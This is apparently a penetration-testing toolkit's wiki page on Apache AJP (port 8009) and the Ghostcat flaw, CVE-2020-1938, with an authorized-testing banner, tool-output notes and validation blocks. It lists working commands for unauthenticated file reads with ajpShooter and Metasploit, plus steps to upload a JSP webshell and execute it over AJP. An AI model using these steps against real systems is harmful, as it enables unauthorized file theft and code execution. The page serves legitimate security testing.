---
service: ajp
title: Apache JServ Protocol (AJP)
ports: 8009
aliases: ajp13, tomcat-ajp
---

# AJP — quick wins

**When you see it:** 8009/tcp open is only a lead. Before you treat Ghostcat (CVE-2020-1938) as
testable you need three independent confirmations: (1) nmap fingerprints the port as `ajp13`, (2) at
least one `ajp-*` NSE script actually returned data, (3) you've independently banner-checked the
Tomcat version (≤ 9.0.30 / 8.5.50 / 7.0.99 is in scope; 9.0.31+/8.5.51+/7.0.100+ ship with the
`requireSecret` attribute and reject connections without a shared secret). Unauth AJP = file read
from the webapp root; RCE only if the target app lets you drop a `.jsp` under `appBase`.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to or execute on
> the target — confirm scope first.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-ajp.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-ajp.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `8009`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_AJP_NSE`
  - `ENUM_NMAP_HOST_TIMEOUT`
  - `ENUM_NMAP_MAX_RETRIES`
  - `ENUM_NMAP_SCRIPT_TIMEOUT`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nmap`

### Phase catalog

- **1 / discovery** — AJP reachability
- **2 / enumeration** — AJP methods/auth checks

### Risk & scope

- Tags: `web`, `tomcat`.
- Priority base: `620`.
- Next action: Review AJP exposure and Ghostcat follow-up hints

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v18 mock-listener sweep (v0.36.18): MOCK-REACHED-CLEAN.
- v19 mock-listener sweep v2 (v0.36.19): MOCK-REACHED-CLEAN.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
# Confirm AJP is open and banner the Tomcat version
nmap -sV -p 8009 H
# Grab server version from the HTTP port (usually co-located):
curl -sI http://H:8080/ | grep -i server
# Attempt read of WEB-INF/web.xml (safe, non-destructive file read):
python3 ajpShooter.py http://H 8009 /WEB-INF/web.xml read
```

## Quick wins

### Ghostcat file read (CVE-2020-1938)
```sh
# Read deployment descriptor — reveals app paths, servlets, auth configuration:
python3 ajpShooter.py http://H 8009 /WEB-INF/web.xml read
```
*Why:* the AJP connector treats the `javax.servlet.include.request_uri` attribute as a
local file path, allowing any file under the webapp root (including `WEB-INF/`) to be
read without authentication. Use `web.xml` to identify which configuration files the
deployed app itself keeps under `/WEB-INF` — do **not** assume `/WEB-INF/../conf/tomcat-users.xml`
reaches Tomcat's global `$CATALINA_BASE/conf`; Ghostcat is scoped to the webapp directory
(`appBase`), and the `..` segment is normalised inside the servlet root, not against the
filesystem.

*Affected:* Tomcat 6.x, 7.x < 7.0.100, 8.x < 8.5.51, 9.x < 9.0.31.

*Tool:* `ajpShooter.py` — `pip install ajpShooter` or
`git clone https://github.com/00theway/Ghostcat-CNVD-2020-10487`.

### Ghostcat file read — Metasploit
```sh
msfconsole -q
use auxiliary/admin/http/tomcat_ghostcat
set RHOSTS H
set RPORT 8009
set FILENAME /WEB-INF/web.xml
run
```
*Why:* same file-read primitive via the Metasploit module; useful when ajpShooter's
Jython dependency is unavailable.

### Ghostcat JSP include RCE (if upload exists) ✏️
```sh
# 1. Upload a JSP webshell through the app's file-upload feature (e.g. profile picture,
#    attachment) — the file must land inside the webapp document root.
# 2. Trigger execution via the AJP include path:
python3 ajpShooter.py http://H 8009 /uploads/shell.jsp eval
# "eval" mode sends the included file for JSP execution rather than raw read.
```
*Why:* CVE-2020-1938 is "potential RCE" — the AJP `require_uri` attribute triggers a
server-side JSP include of any file in the webroot. If an attacker can upload a `.jsp`
(or rename a file to `.jsp`), the include executes it on the server.

## Decision gate after the dispatcher fires

Before you launch ajpShooter or the Metasploit module:
1. **Confirm the Tomcat version independently.** `enum-ajp.sh` runs no `-sV` sweep and
   never extracts a version banner — pull it from the HTTP connector (`curl -sI http://H:8080/`)
   or from `enum-http.sh`'s saved output. "UNAUTH" in the dispatcher's finding only means
   the `ajp-auth` NSE script did **not** return the exact string `Authentication: Required`;
   that happens whenever ajp-auth parses cleanly AND when it fails to parse the connector at
   all, so it is not proof the connector is actually open.
2. **Check connector-secret state.** 9.0.31+/8.5.51+/7.0.100+ require a shared secret; without
   it the AJP exchange fails and Ghostcat is not viable regardless of the port status.
3. **Branch to the manager path.** If the dispatcher confirmed Tomcat and HTTP is also open,
   check `/manager/html` — a WAR-upload RCE on a reachable manager app is often faster than
   Ghostcat-then-upload-then-include.

## aranum helpers
- `aranumtoolkit/network/enum-ajp.sh` — nmap `ajp-headers,ajp-methods,ajp-auth`
  (NSE script-timeout 30 s, host-timeout 90 s). Does NOT run `-sV` or any Ghostcat
  file-read — only broker enumeration. Hit conditions: nmap must fingerprint the port
  as `ajp13` AND at least one `ajp-*` script must have printed `| ajp-<name>:` evidence,
  both or no hit. Informational line "port X/tcp confirmed open — AJP13" fires even when
  no finding is reported, so always open `$OUT/$ip/ajp_${port}.txt` after a "UNAUTH" hit —
  the UNAUTH heuristic is triggered by the **absence** of `Authentication: Required`,
  which is also the case when the auth script failed.

Tomcat Manager is a common AJP mount and when it responds the dispatcher records an `auth required` challenge, which the operator then has to beat with working login credentials before anything else can run.


## Gotchas
- AJP is typically bound to `0.0.0.0` by default on older Tomcat installs but may be
  loopback-only on newer or hardened deployments — confirm reachability before testing.
- Tomcat 9.0.31+ / 8.5.51+ / 7.0.100+ require `secret` attribute on the AJP connector —
  without the correct shared secret the connection is rejected; check `server.xml` if you
  have LFI already.
- File read is limited to the webapp directory (`appBase`); files outside it
  (e.g. `/etc/passwd`) are not reachable through Ghostcat.
- If only HTTP (8080) is open but AJP (8009) is filtered, check for nginx/httpd
  reverse-proxy configs that forward AJP internally — Ghostcat is still exploitable from
  the web port via request smuggling in some configurations.
- RCE requires the upload landing inside `appBase` — a file stored in `/tmp` or a
  separate partition won't be served by the AJP include.

## Sources
- HackTricks `8009-pentesting-apache-jserv-protocol-ajp`; Hackviser Apache Tomcat
  Pentesting; Tenable CVE-2020-1938 advisory; NVD CVE-2020-1938.

Ghostcat is an unauthenticated read primitive against the AJP connector — the dispatcher emits the UNAUTH finding when the probe reaches the connector without credentials, and no password is required to pull `WEB-INF/web.xml` once it does.

<!-- rev10:capabilities:start -->
<!-- synced from enum-ajp.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--output`
- `--port`
- `--targets`
- `--timeout`

### External tools used

`host`, `nmap`

### CVEs / KB references

- [CVE-2020-1938](https://nvd.nist.gov/vuln/detail/CVE-2020-1938)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-ajp.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `tomcat:9`

**Wire-protocol surface:** tomcat:9 serves AJP/1.3 on 8009/tcp by default (Tomcat's built-in connector).

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `1.38s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

